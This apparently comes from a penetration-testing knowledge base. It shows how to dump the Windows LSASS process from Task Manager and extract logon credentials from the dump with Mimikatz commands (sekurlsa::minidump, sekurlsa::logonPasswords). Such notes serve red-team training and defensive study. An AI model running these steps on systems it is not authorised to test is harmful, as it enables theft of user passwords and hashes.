---
description: >-
  Active Directory security notes for Extracting LSASS via Task Manager, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps.
icon: key
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---

# Extracting LSASS via Task Manager

### Creation of the dump

In Windows:

```bash
Task Manager -> Details -> lsass.exe -> Create dump file
```

<figure><img src="../../.gitbook/assets/image (3300).png" alt=""><figcaption></figcaption></figure>

The file is usually created in:

* C:\Users\user1\AppData\Local\Temp

<figure><img src="../../.gitbook/assets/image (3301).png" alt="" width="481"><figcaption></figcaption></figure>

### Analysis you dump with Mimikatz

Run:

```powershell
.\mimikatz.exe
```

Then we load the dump:

```bash
sekurlsa::minidump C:\Users\user1\AppData\Local\Temp\lsass.DMP

sekurlsa::logonPasswords
```

This allows the information present in the memory dump to be analyzed.

<figure><img src="../../.gitbook/assets/image (3302).png" alt=""><figcaption></figcaption></figure>
